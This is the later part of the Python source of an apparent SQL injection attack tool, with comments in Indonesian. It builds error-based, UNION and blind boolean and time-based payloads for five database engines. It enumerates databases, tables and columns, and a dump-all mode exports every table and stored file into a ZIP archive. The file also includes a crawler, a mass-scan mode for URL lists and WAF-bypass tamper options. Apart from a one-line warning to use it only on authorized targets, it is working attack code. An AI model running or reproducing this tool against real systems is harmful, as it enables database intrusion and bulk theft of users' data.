        tmpl = PAYLOADS.get("union", {}).get("union_null", "[P] UNION ALL SELECT [COLS][S]")
        pl = apply_tamper(render(tmpl, u["prefix"], u["suffix"], cols=",".join(parts)))
        r = self.req.send(self.point, self.point.value + pl)
        if not r.ok:
            return None
        m = re.search(re.escape(mark1) + r"(.*?)" + re.escape(mark2), r.text, re.S)
        return m.group(1) if m else None

    def _error_vector(self, pfx, sfx, sub):
        """Vektor error-based khusus-ekstraksi per DBMS (satu delimiter, tanpa dobel ~)."""
        rnd = rnd_int()
        if self.dbms in ("MySQL", "MariaDB", "Drizzle", "TiDB"):
            core = " AND extractvalue(%d,concat(0x7e,(%s)))" % (rnd, sub)
            grep = r"XPATH syntax error: '~([^'~<]{0,40})"
        elif self.dbms == "PostgreSQL":
            core = " AND %d=cast(('~'||(%s)) as numeric)" % (rnd, sub)
            grep = r'invalid input syntax for (?:type )?numeric: "~([^"]*)"'
        elif self.dbms == "Microsoft SQL Server":
            core = " AND %d=convert(int,('~'+(%s)))" % (rnd, sub)
            grep = r"converting the (?:varchar|nvarchar) value '~([^']*)'"
        elif self.dbms == "Oracle":
            core = " AND %d=utl_inaddr.get_host_name('~'||(%s))" % (rnd, sub)
            grep = r"~([^'~\n]{0,60})"
        else:  # SQLite / generic
            core = " AND %d=('~'||(%s))" % (rnd, sub)
            grep = r"~([^'~<]{0,60})"
        return "[P]%s[S]" % core, grep

    def _via_error(self, query):
        """Error-based dgn paging substring agar nilai panjang tetap terbaca utuh."""
        pfx = self.f.techniques["E"]["prefix"]; sfx = self.f.techniques["E"]["suffix"]
        chunk = 20
        off = 1
        acc = ""
        guard = 0
        while guard < 300:
            guard += 1
            sub = self.dia["substr"].format(q=query, i=off, n=chunk)
            tmpl, grep = self._error_vector(pfx, sfx, sub)
            pl = apply_tamper(render(tmpl, pfx, sfx))
            r = self.req.send(self.point, self.point.value + pl)
            if not r.ok:
                break
            m = re.search(grep, r.text)
            if not m:
                break
            piece = m.group(1)
            if piece == "":
                break
            # guard: jika respons memantulkan payload kita sendiri (bukan nilai), stop
            if any(tok in piece for tok in ("MID(", "SUBSTR(", "SUBSTRING(", "concat(", "CONCAT(")):
                break
            acc += piece
            if len(piece) < chunk or len(acc) > 8192:
                break
            off += chunk
        return acc or None

    # --- blind boolean: binary search ---
    def _blind_true(self, cond):
        bt = self.f.techniques["B"]
        tmpl = "[P] AND %s[S]" % cond
        pl = apply_tamper(render(tmpl, bt["prefix"], bt["suffix"]))
        r = self.req.send(self.point, self.point.value + pl)
        base_true = getattr(self, "_btrue_ntext", None)
        if base_true is None:
            rt = self.req.send(self.point, self.point.value + bt["true"])
            self._btrue_ntext = rt.ntext
            base_true = rt.ntext
        return r.ok and ratio(base_true, r.ntext) >= 0.95

    def _blind_time(self, cond):
        tt = self.f.techniques["T"]
        T = CONF.get("sleep", 5)
        tmpl = "[P] AND IF((%s),SLEEP(%d),0)[S]" % (cond, T)
        if self.dbms == "PostgreSQL":
            tmpl = "[P] AND (CASE WHEN (%s) THEN (SELECT %d FROM PG_SLEEP(%d)) ELSE 0 END)=%d[S]" % (cond, 0, T, 0)
        elif self.dbms == "Microsoft SQL Server":
            tmpl = "[P] IF(%s) WAITFOR DELAY '0:0:%d'[S]" % (cond, T)
        pl = apply_tamper(render(tmpl, tt["prefix"], tt["suffix"]))
        r = self.req.send(self.point, self.point.value + pl)
        return r.ok and r.elapsed >= T * 0.85

    def _blind(self, query, how):
        length_q = self.dia["length"].format(q=query)
        # cari panjang
        lo, hi = 0, 128
        if not how("%s>0" % length_q):
            return ""
        while how("%s>%d" % (length_q, hi)) and hi < 4096:
            lo = hi; hi *= 2
        while lo < hi:
            mid = (lo + hi) // 2
            if how("%s>%d" % (length_q, mid)):
                lo = mid + 1
            else:
                hi = mid
        length = lo
        chars = []
        for i in range(1, length + 1):
            ascii_q = self.dia["ascii"].format(q=query, i=i)
            a, b = 32, 126
            if how("%s>126" % ascii_q):
                a, b = 127, 255
            while a < b:
                mid = (a + b) // 2
                if how("%s>%d" % (ascii_q, mid)):
                    a = mid + 1
                else:
                    b = mid
            chars.append(chr(a))
            if CONF.get("verbose"):
                sys.stdout.write("\r    [blind] %s" % "".join(chars)); sys.stdout.flush()
        if CONF.get("verbose"):
            sys.stdout.write("\n")
        return "".join(chars)

    def _via_blind_bool(self, query):
        return self._blind(query, self._blind_true)

    def _via_blind_time(self, query):
        return self._blind(query, self._blind_time)

    # --- API enumerasi tingkat tinggi ---
    def banner(self):      return self.fetch(self.enum_q.get("banner", "@@version"))
    def current_user(self): return self.fetch(self.enum_q.get("current_user", "current_user()"))
    def current_db(self):  return self.fetch(self.enum_q.get("current_db", "database()"))
    def hostname(self):    return self.fetch(self.enum_q.get("hostname", "@@hostname"))

    def dbs(self):
        v = self.fetch(self.enum_q.get("dbs", ""))
        return [x for x in re.split(r"[|,]", v) if x] if v else []

    def tables(self, db):
        q = self.enum_q.get("tables", "")
        if self.dbms in ("MySQL", "MariaDB", "Drizzle", "TiDB"):
            q = q.replace("[DB]", to_hex(db))
        else:
            q = q.replace("[DB]", db)
        v = self.fetch(q)
        return [x for x in re.split(r"[|,]", v) if x] if v else []

    def columns(self, db, tbl):
        q = self.enum_q.get("columns", "")
        if self.dbms in ("MySQL", "MariaDB", "Drizzle", "TiDB"):
            q = q.replace("[DB]", to_hex(db)).replace("[TBL]", to_hex(tbl))
        else:
            q = q.replace("[DB]", db).replace("[TBL]", tbl)
        v = self.fetch(q)
        return [x for x in re.split(r"[|,]", v) if x] if v else []

    def dump(self, db, tbl, cols):
        colexpr = cols[0] if len(cols) == 1 else self._concat_cols(cols)
        if self.dbms in ("MySQL", "MariaDB", "Drizzle", "TiDB"):
            tref = "`%s`.`%s`" % (db, tbl)
            q = "(SELECT group_concat(%s SEPARATOR 0x7c) FROM %s)" % (colexpr, tref)
        elif self.dbms == "PostgreSQL":
            q = "(SELECT string_agg(%s::text,'|') FROM %s)" % (colexpr, tbl)
        elif self.dbms == "Microsoft SQL Server":
            tref = "%s..%s" % (db, tbl) if db else tbl
            q = "(SELECT STRING_AGG(CAST(%s AS NVARCHAR(4000)),'|') FROM %s)" % (colexpr, tref)
        elif self.dbms == "Oracle":
            q = "(SELECT listagg(%s,'|') WITHIN GROUP (ORDER BY 1) FROM %s)" % (colexpr, tbl)
        else:  # SQLite
            q = "(SELECT group_concat(%s,'|') FROM %s)" % (colexpr, tbl)
        v = self.fetch(q)
        return v.split("|") if v else []

    def _concat_cols(self, cols):
        if self.dbms in ("MySQL", "MariaDB", "Drizzle", "TiDB"):
            return "CONCAT_WS(0x3a," + ",".join(cols) + ")"
        if self.dbms == "PostgreSQL":
            return "||':'||".join("COALESCE(%s::text,'')" % c for c in cols)
        if self.dbms == "Microsoft SQL Server":
            return "+':'+".join("ISNULL(CAST(%s AS NVARCHAR(4000)),'')" % c for c in cols)
        return "||':'||".join(cols)


    # --- util tabel / referensi ---
    def _tref(self, db, tbl):
        if self.dbms in ("MySQL", "MariaDB", "Drizzle", "TiDB"):
            return "`%s`.`%s`" % (db, tbl)
        if self.dbms == "Microsoft SQL Server":
            return "%s..%s" % (db, tbl) if db else tbl
        return tbl

    def row_count(self, db, tbl):
        q = "SELECT COUNT(*) FROM %s" % self._tref(db, tbl)
        v = self.fetch(q)
        try:
            return int(v) if v else 0
        except Exception:
            return 0

    def fetch_hex(self, query):
        """Ambil representasi hex dari nilai query (untuk BLOB / file)."""
        if self.dbms in ("MySQL", "MariaDB", "Drizzle", "TiDB"):
            q = "SELECT HEX((%s))" % query
        elif self.dbms == "PostgreSQL":
            q = "SELECT encode((%s)::bytea, 'hex')" % query
        elif self.dbms == "Microsoft SQL Server":
            q = "SELECT CONVERT(VARCHAR(MAX), (%s), 2)" % query
        elif self.dbms == "Oracle":
            q = "SELECT RAWTOHEX((%s)) FROM DUAL" % query
        else:  # SQLite
            q = "SELECT hex((%s))" % query
        return self.fetch(q)

    def is_file_column(self, col):
        return bool(FILELIKE_NAMES.search(col or ""))

    def dump_file_column(self, db, tbl, col, out_dir):
        """Unduh isi kolom file (gambar/dokumen/lainnya) baris per baris."""
        os.makedirs(out_dir, exist_ok=True)
        count = self.row_count(db, tbl)
        if count == 0:
            return []
        files = []
        for i in range(count):
            if self.dbms in ("MySQL", "MariaDB", "Drizzle", "TiDB", "SQLite"):
                q = "SELECT %s FROM %s LIMIT 1 OFFSET %d" % (col, self._tref(db, tbl), i)
            else:
                q = "SELECT %s FROM %s" % (col, self._tref(db, tbl))
            hex_data = self.fetch_hex(q)
            if not hex_data:
                continue
            # bersihkan prefix 0x / whitespace yang kadang disertakan DB
            h = hex_data.strip()
            if h.startswith("0x") or h.startswith("0X"):
                h = h[2:]
            raw = None
            try:
                raw = binascii.unhexlify(h)
            except Exception:
                # coba sebagai base64 (beberapa aplikasi simpan file sebagai base64 teks)
                try:
                    raw = base64.b64decode(h, validate=False)
                except Exception:
                    raw = None
            if not raw:
                continue
            ext = guess_ext_from_bytes(raw)
            # jika isinya ternyata teks (bukan binary), simpan sebagai .txt
            if ext == ".bin":
                try:
                    txt = raw.decode("utf-8")
                    if all(c in string.printable or c in "\n\r\t" for c in txt[:200]):
                        ext = ".txt"
                except Exception:
                    pass
            fname = "row_%d%s" % (i, ext)
            fpath = os.path.join(out_dir, fname)
            with open(fpath, "wb") as fh:
                fh.write(raw)
            files.append({
                "row": i,
                "column": col,
                "file": fname,
                "size": len(raw),
                "mime": mimetypes.guess_type(fname)[0] or "application/octet-stream",
            })
            if CONF.get("verbose"):
                dbg("unduh %s/%s (%d bytes)" % (fname, col, len(raw)))
        return files


# ----------------------------------------------------------------------------
# Crawler sederhana (cari parameter injectable di satu halaman)
# ----------------------------------------------------------------------------
def crawl(base_url, limit=50):
    found = set()
    try:
        r = requests.get(base_url, timeout=CONF.get("timeout", 20), verify=False,
                         headers={"User-Agent": USER_AGENTS[0]})
        host = urlsplit(base_url).netloc
        for m in re.finditer(r'href=["\']([^"\']+)["\']', r.text, re.I):
            link = m.group(1)
            if link.startswith("#") or link.lower().startswith("javascript:") or link.lower().startswith("mailto:"):
                continue
            if link.startswith("//"):
                link = urlsplit(base_url).scheme + ":" + link
            elif link.startswith("/"):
                p = urlsplit(base_url)
                link = "%s://%s%s" % (p.scheme, p.netloc, link)
            elif not link.startswith("http"):
                p = urlsplit(base_url)
                link = "%s://%s/%s" % (p.scheme, p.netloc, link.lstrip("/"))
            if urlsplit(link).netloc != host:
                continue
            if "?" in link and "=" in link:
                found.add(link)
            if len(found) >= limit:
                break
    except Exception as e:
        err("crawl gagal: %s" % e)
    return sorted(found)


# ----------------------------------------------------------------------------
# Laporan
# ----------------------------------------------------------------------------
def summarize(url, findings, scanner, out_dir):
    out("")
    out(C.c(C.B, "═" * 64))
    if not findings:
        warn("tidak ditemukan titik injeksi SQL pada: %s" % url)
        out(C.c(C.B, "═" * 64))
        return
    good("TARGET RENTAN: %s" % C.c(C.W, url))
    if scanner.waf_vendor:
        warn("WAF/IPS terdeteksi: %s" % scanner.waf_vendor)
    for f in findings:
        dbms = f.dbms or CONF.get("dbms") or "?"
        out("  %s %s" % (C.c(C.G, "•"), C.c(C.W, f.point.label())))
        out("      DBMS   : %s" % C.c(C.Y, dbms))
        for t, d in f.techniques.items():
            extra = ""
            if t == "U":
                extra = " (%d kolom, tampil #%d)" % (d.get("cols", 0), d.get("vis", 0))
            if t == "T":
                extra = " (delay %ss)" % d.get("delay", "?")
            out("      teknik : [%s] %s%s" % (C.c(C.G, t), TECH_NAME.get(t, t), extra))
            if CONF.get("verbose") and d.get("payload"):
                out("        payload: %s" % C.c(C.GR, d["payload"][:160]))
    out(C.c(C.B, "═" * 64))

    # simpan
    try:
        os.makedirs(out_dir, exist_ok=True)
        with open(os.path.join(out_dir, "vuln.txt"), "a", encoding="utf-8") as fh:
            fh.write(url + "\n")
        rec = {"url": url, "waf": scanner.waf_vendor, "time": time.strftime("%Y-%m-%d %H:%M:%S"),
               "findings": [{"place": f.point.place, "param": f.point.name, "dbms": f.dbms,
                             "techniques": {k: {kk: vv for kk, vv in v.items() if kk != "payload" or CONF.get("verbose")}
                                            for k, v in f.techniques.items()}} for f in findings]}
        with open(os.path.join(out_dir, "report.jsonl"), "a", encoding="utf-8") as fh:
            fh.write(json.dumps(rec, ensure_ascii=False) + "\n")
        info("hasil disimpan ke %s/" % out_dir)
    except Exception as e:
        err("gagal simpan laporan: %s" % e)


def run_enumeration(req, findings, scanner):
    if not findings:
        return
    f = findings[0]
    dbms = f.dbms or CONF.get("dbms") or "MySQL"
    en = Enumerator(req, f, dbms)
    out("")
    info("mulai enumerasi via %s (%s)" % (dbms, ",".join(f.techniques.keys())))
    try:
        if CONF.get("banner"):
            out("  banner       : %s" % C.c(C.W, en.banner()))
        if CONF.get("current_user"):
            out("  current user : %s" % C.c(C.W, en.current_user()))
        if CONF.get("current_db"):
            out("  current db   : %s" % C.c(C.W, en.current_db()))
        if CONF.get("hostname"):
            out("  hostname     : %s" % C.c(C.W, en.hostname()))
        if CONF.get("get_dbs"):
            d = en.dbs()
            out("  databases (%d): %s" % (len(d), ", ".join(d)))
        if CONF.get("get_tables"):
            db = CONF.get("db") or en.current_db()
            t = en.tables(db)
            out("  tables @%s (%d): %s" % (db, len(t), ", ".join(t)))
        if CONF.get("get_columns") and CONF.get("tbl"):
            db = CONF.get("db") or en.current_db()
            c = en.columns(db, CONF["tbl"])
            out("  columns @%s.%s (%d): %s" % (db, CONF["tbl"], len(c), ", ".join(c)))
        if CONF.get("do_dump") and CONF.get("tbl"):
            db = CONF.get("db") or en.current_db()
            cols = CONF["cols"].split(",") if CONF.get("cols") else en.columns(db, CONF["tbl"])
            rows = en.dump(db, CONF["tbl"], cols)
            out("  dump %s.%s [%s]:" % (db, CONF["tbl"], ",".join(cols)))
            for row in rows[:200]:
                out("    %s" % C.c(C.W, row))
        if CONF.get("dump_all"):
            domain = (req.netloc or "target").replace(":", "_").replace("/", "_")
            dump_dir = os.path.join(CONF["output_dir"], "dump-all-" + domain)
            os.makedirs(dump_dir, exist_ok=True)
            dbs = en.dbs()
            out("  databases (%d): %s" % (len(dbs), ", ".join(dbs)))
            manifest = []
            for dbname in dbs:
                try:
                    tables = en.tables(dbname)
                except Exception as e:
                    err("gagal ambil tabel @%s: %s" % (dbname, e))
                    continue
                out("  tables @%s (%d): %s" % (dbname, len(tables), ", ".join(tables)))
                db_dir = os.path.join(dump_dir, dbname)
                os.makedirs(db_dir, exist_ok=True)
                with open(os.path.join(db_dir, "tables.json"), "w", encoding="utf-8") as fh:
                    json.dump(tables, fh, ensure_ascii=False, indent=2)
                for tbl in tables:
                    try:
                        cols = en.columns(dbname, tbl)
                    except Exception as e:
                        err("gagal ambil kolom @%s.%s: %s" % (dbname, tbl, e))
                        continue
                    out("  columns @%s.%s (%d): %s" % (dbname, tbl, len(cols), ", ".join(cols)))
                    tbl_dir = os.path.join(db_dir, tbl)
                    os.makedirs(tbl_dir, exist_ok=True)
                    with open(os.path.join(tbl_dir, "columns.json"), "w", encoding="utf-8") as fh:
                        json.dump(cols, fh, ensure_ascii=False, indent=2)
                    try:
                        rows = en.dump(dbname, tbl, cols)
                    except Exception as e:
                        err("gagal dump @%s.%s: %s" % (dbname, tbl, e))
                        continue
                    out("  dump %s.%s [%s] (%d baris):" % (dbname, tbl, ",".join(cols), len(rows)))
                    data_rows = []
                    for row in rows[:2000]:
                        out("    %s" % C.c(C.W, row))
                        data_rows.append(row)
                    with open(os.path.join(tbl_dir, "data.json"), "w", encoding="utf-8") as fh:
                        json.dump({"columns": cols, "rows": data_rows}, fh, ensure_ascii=False, indent=2)
                    manifest.append({"db": dbname, "table": tbl, "columns": cols,
                                     "rows": len(data_rows), "file": os.path.join(tbl_dir, "data.json")})
                    # --- unduh kolom file (gambar/dokumen/BLOB) ---
                    if not CONF.get("no_files"):
                        file_cols = [c for c in cols if en.is_file_column(c)]
                        if file_cols:
                            files_dir = os.path.join(tbl_dir, "files")
                            os.makedirs(files_dir, exist_ok=True)
                            out("  files @%s.%s: kolom file terdeteksi %s" % (dbname, tbl, ", ".join(file_cols)))
                            for fcol in file_cols:
                                try:
                                    flist = en.dump_file_column(dbname, tbl, fcol, files_dir)
                                except Exception as e:
                                    err("gagal unduh file @%s.%s.%s: %s" % (dbname, tbl, fcol, e))
                                    continue
                                if flist:
                                    out("    %s: %d berkas diunduh ke files/" % (fcol, len(flist)))
                                    manifest.append({"db": dbname, "table": tbl, "column": fcol,
                                                     "files": flist, "dir": files_dir})
            with open(os.path.join(dump_dir, "manifest.json"), "w", encoding="utf-8") as fh:
                json.dump(manifest, fh, ensure_ascii=False, indent=2)
            # --- buat arsip ZIP lengkap untuk diunduh ---
            zip_path = os.path.join(CONF["output_dir"], "dump-all-%s.zip" % domain)
            try:
                with zipfile.ZipFile(zip_path, "w", zipfile.ZIP_DEFLATED) as zf:
                    for root, _dirs, files in os.walk(dump_dir):
                        for fn in files:
                            full = os.path.join(root, fn)
                            rel = os.path.relpath(full, dump_dir)
                            zf.write(full, rel)
                info("ARSIP UNDUH: %s (semua hasil dump-all termasuk berkas file/gambar)" % zip_path)
            except Exception as e:
                err("gagal buat arsip ZIP: %s" % e)
            info("dump-all selesai. Semua hasil tersimpan di %s/ (indeks: manifest.json)" % dump_dir)
    except KeyboardInterrupt:
        warn("enumerasi dihentikan user")
    except Exception as e:
        err("enumerasi error: %s" % e)


# ----------------------------------------------------------------------------
# Scan satu URL
# ----------------------------------------------------------------------------
def scan_url(url, method="GET", data=None):
    req = Requester(url, method=method, data=data,
                    cookies=CONF.get("cookie"), headers=CONF.get("headers"))
    pts = req.points()
    if not pts:
        warn("tidak ada parameter yang bisa diuji di: %s (pakai tanda * atau tambahkan ?param=val)" % url)
        return [], req, Scanner(req)
    info("target: %s  | metode %s | %d titik | %d thread" %
         (C.c(C.W, url), req.method, len(pts), CONF.get("threads", 10)))
    scanner = Scanner(req)
    findings = []
    for p in pts:
        try:
            f = scanner.scan_point(p)
        except KeyboardInterrupt:
            warn("dilewati (Ctrl-C)")
            continue
        except Exception as e:
            err("error saat scan titik: %s" % e)
            continue
        if f:
            findings.append(f)
            if not CONF.get("scan_all_params"):
                # tetap lanjut titik lain hanya bila diminta; default cukup laporkan semua yg rentan
                pass
    info("total request terkirim: %d" % req.count)
    return findings, req, scanner


# ----------------------------------------------------------------------------
# Blitz: mode super-cepat (heuristik error/blank saja) utk mass-list
# ----------------------------------------------------------------------------
def blitz(url):
    try:
        req = Requester(url, cookies=CONF.get("cookie"), headers=CONF.get("headers"))
        pts = req.points()
        for p in pts:
            base = req.send(p, p.value)
            for probe in ("'", "%27", "')", "\"", "'-- -"):
                r = req.send(p, p.value + probe)
                if not r.ok:
                    continue
                dbms, _ = match_dbms_error(r.text)
                if dbms and not match_dbms_error(base.text)[0]:
                    good("[BLITZ] %s | %s | kutip=%r | %s" % (C.c(C.G, "VULN"), url, probe, C.c(C.Y, dbms)))
                    return url
                if base.status == 200 and (r.status >= 500 or (base.length > 200 and r.length < base.length * 0.3)):
                    warn("[BLITZ] kandidat blank-page: %s (kutip %r)" % (url, probe))
                    return url
        return None
    except Exception as e:
        dbg("blitz error %s: %s" % (url, e))
        return None


# ----------------------------------------------------------------------------
# main
# ----------------------------------------------------------------------------
def build_parser():
    p = argparse.ArgumentParser(
        prog="security77.py", add_help=True,
        description="%s v%s — SQL injection scanner (gunakan hanya untuk target berizin)" % (APP, VERSION),
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="Contoh:\n"
               "  python3 security77.py -u 'http://site/x.php?id=1' --banner --current-db\n"
               "  python3 security77.py -u 'http://site/x.php?id=1' --level 3 --thorough -v\n"
               "  python3 security77.py -m targets.txt --blitz --threads 20\n"
               "  python3 security77.py -u 'http://site/x.php?id=1' --dbs\n"
               "  python3 security77.py -u 'http://site/s.php?id=1' -D shop -T users -C user,pass --dump\n")
    t = p.add_argument_group("Target")
    t.add_argument("-u", "--url", help="URL target (pakai ?param=nilai, atau tanda * utk titik kustom)")
    t.add_argument("-m", "--list", help="file berisi daftar URL (mass scan)")
    t.add_argument("--data", help="data POST (mis. 'id=1&cat=2'); mengaktifkan metode POST")
    t.add_argument("--cookie", help="header Cookie (mis. 'PHPSESSID=..;a=b')")
    t.add_argument("-H", "--header", action="append", default=[], help="header tambahan 'Nama: nilai' (boleh berulang)")
    t.add_argument("--referer", help="header Referer")
    t.add_argument("--user-agent", help="User-Agent kustom")
    t.add_argument("--crawl", action="store_true", help="crawl URL utk menemukan parameter, lalu scan")

    d = p.add_argument_group("Deteksi")
    d.add_argument("--level", type=int, default=1, choices=range(1, 6), help="kedalaman boundary 1..5 (default 1)")
    d.add_argument("--risk", type=int, default=1, choices=range(1, 4), help="risiko payload 1..3 (default 1)")
    d.add_argument("--technique", default="BEUTS", help="teknik: subset dari B,E,U,T,S (default BEUTS)")
    d.add_argument("--dbms", help="paksa DBMS (MySQL, PostgreSQL, 'Microsoft SQL Server', Oracle, SQLite)")
    d.add_argument("--prefix", help="prefix injeksi kustom")
    d.add_argument("--suffix", help="suffix injeksi kustom")
    d.add_argument("--sleep", type=int, default=5, help="detik delay utk time-based (default 5)")
    d.add_argument("--thorough", action="store_true", help="uji semua teknik walau sudah ketemu satu")
    d.add_argument("--blitz", action="store_true", help="mode super cepat: heuristik error/blank saja (bagus utk -m)")
    d.add_argument("--test-cookie", action="store_true", help="ikut uji parameter cookie")
    d.add_argument("--test-ua", action="store_true", help="ikut uji header User-Agent (level>=3)")

    e = p.add_argument_group("Enumerasi (bukti/asesmen)")
    e.add_argument("--banner", action="store_true", help="ambil versi/banner DBMS")
    e.add_argument("--current-user", action="store_true", dest="current_user", help="user DB saat ini")
    e.add_argument("--current-db", action="store_true", dest="current_db", help="database saat ini")
    e.add_argument("--hostname", action="store_true", help="hostname server DB")
    e.add_argument("--dbs", action="store_true", dest="get_dbs", help="daftar database")
    e.add_argument("--tables", action="store_true", dest="get_tables", help="daftar tabel (pakai -D)")
    e.add_argument("--columns", action="store_true", dest="get_columns", help="daftar kolom (pakai -D -T)")
    e.add_argument("--dump", action="store_true", dest="do_dump", help="dump data (pakai -D -T [-C])")
    e.add_argument("--dump-all", action="store_true", dest="dump_all", help="dump SEMUA database, tabel, dan kolom secara otomatis")
    e.add_argument("--no-files", action="store_true", dest="no_files", help="dump-all: jangan unduh berkas file/gambar (hanya teks)")
    e.add_argument("-D", dest="db", help="nama database")
    e.add_argument("-T", dest="tbl", help="nama tabel")
    e.add_argument("-C", dest="cols", help="kolom (dipisah koma)")

    n = p.add_argument_group("Jaringan & performa")
    n.add_argument("--threads", type=int, default=10, help="jumlah thread (default 10)")
    n.add_argument("--timeout", type=float, default=20, help="timeout detik (default 20)")
    n.add_argument("--delay", type=float, default=0, help="jeda antar request (detik)")
    n.add_argument("--retries", type=int, default=2, help="retry saat gagal (default 2)")
    n.add_argument("--proxy", help="proxy mis. http://127.0.0.1:8080")
    n.add_argument("--random-agent", action="store_true", dest="random_agent", help="acak User-Agent")
    n.add_argument("--no-redirect", action="store_true", dest="no_redirect", help="jangan ikuti redirect")
    n.add_argument("--tamper", help="tamper WAF-bypass dipisah koma (lihat data/tamper.py)")

    o = p.add_argument_group("Lain-lain")
    o.add_argument("-v", "--verbose", action="store_true", help="output detail (payload, progress blind)")
    o.add_argument("--no-color", action="store_true", help="matikan warna")
    o.add_argument("--output-dir", default=os.path.join(HERE, "output"), help="folder hasil")
    o.add_argument("--batch", action="store_true", help="non-interaktif, pakai default")
    o.add_argument("--list-tamper", action="store_true", help="tampilkan daftar tamper lalu keluar")
    return p


def main():
    parser = build_parser()
    args = parser.parse_args()

    if args.no_color:
        C.enabled = False

    if args.list_tamper:
        if TAMPER:
            out("Tamper tersedia:")
            for name in sorted(TAMPER.TAMPERS.keys()):
                doc = (TAMPER.TAMPERS[name].__doc__ or "").strip().splitlines()
                out("  %-20s %s" % (name, doc[0] if doc else ""))
        return 0

    headers = {}
    for h in args.header:
        if ":" in h:
            k, v = h.split(":", 1)
            headers[k.strip()] = v.strip()

    CONF.update(dict(
        level=args.level, risk=args.risk, technique=args.technique.upper(), dbms=args.dbms,
        prefix=args.prefix, suffix=args.suffix, sleep=args.sleep, thorough=args.thorough,
        threads=max(1, args.threads), timeout=args.timeout, delay=args.delay, retries=args.retries,
        proxy=args.proxy, random_agent=args.random_agent, no_redirect=args.no_redirect,
        tamper=args.tamper, verbose=args.verbose, user_agent=args.user_agent, referer=args.referer,
        cookie=args.cookie, headers=headers, output_dir=args.output_dir,
        banner=args.banner, current_user=args.current_user, current_db=args.current_db,
        hostname=args.hostname, get_dbs=args.get_dbs, get_tables=args.get_tables,
        get_columns=args.get_columns, do_dump=args.do_dump, dump_all=args.dump_all, no_files=args.no_files, db=args.db, tbl=args.tbl, cols=args.cols,
        test_cookie=args.test_cookie, test_ua=args.test_ua, batch=args.batch,
    ))

    if C.enabled:
        sys.stdout.write(C.c(C.CY, BANNER) + "\n")
    else:
        sys.stdout.write(BANNER + "\n")
    out(C.c(C.Y, "  ! Hanya untuk aset milik sendiri / target dengan izin tertulis.\n"))

    want_enum = any([args.banner, args.current_user, args.current_db, args.hostname,
                     args.get_dbs, args.get_tables, args.get_columns, args.do_dump, args.dump_all])

    # ---- mass list ----
    if args.list:
        try:
            with open(args.list, "r", encoding="utf-8", errors="ignore") as fh:
                urls = [x.strip() for x in fh if x.strip() and not x.strip().startswith("#")]
        except Exception as e:
            err("gagal baca list: %s" % e); return 2
        info("mass scan: %d URL" % len(urls))
        if args.blitz:
            hits = []
            with futures.ThreadPoolExecutor(max_workers=CONF["threads"]) as ex:
                for res in ex.map(blitz, urls):
                    if res:
                        hits.append(res)
            os.makedirs(args.output_dir, exist_ok=True)
            with open(os.path.join(args.output_dir, "vuln.txt"), "a", encoding="utf-8") as fh:
                for h in hits:
                    fh.write(h + "\n")
            out("")
            good("BLITZ selesai: %d/%d kandidat rentan (tersimpan di %s/vuln.txt)" %
                 (len(hits), len(urls), args.output_dir))
        else:
            for u in urls:
                findings, req, scanner = scan_url(u, method="POST" if args.data else "GET", data=args.data)
                summarize(u, findings, scanner, args.output_dir)
                if findings and want_enum:
                    run_enumeration(req, findings, scanner)
        return 0

    # ---- single url ----
    if not args.url:
        parser.print_help()
        return 1

    targets = [args.url]
    if args.crawl:
        info("crawling %s ..." % args.url)
        targets = crawl(args.url) or [args.url]
        info("ditemukan %d URL berparameter" % len(targets))

    any_vuln = False
    for u in targets:
        if args.blitz:
            blitz(u); continue
        findings, req, scanner = scan_url(u, method="POST" if args.data else "GET", data=args.data)
        summarize(u, findings, scanner, args.output_dir)
        if findings:
            any_vuln = True
            if want_enum:
                run_enumeration(req, findings, scanner)
    return 0 if any_vuln or not args.url else 0


if __name__ == "__main__":
    try:
        sys.exit(main())
    except KeyboardInterrupt:
        out("\n" + C.c(C.Y, "[!] dihentikan user"))
        sys.exit(130)
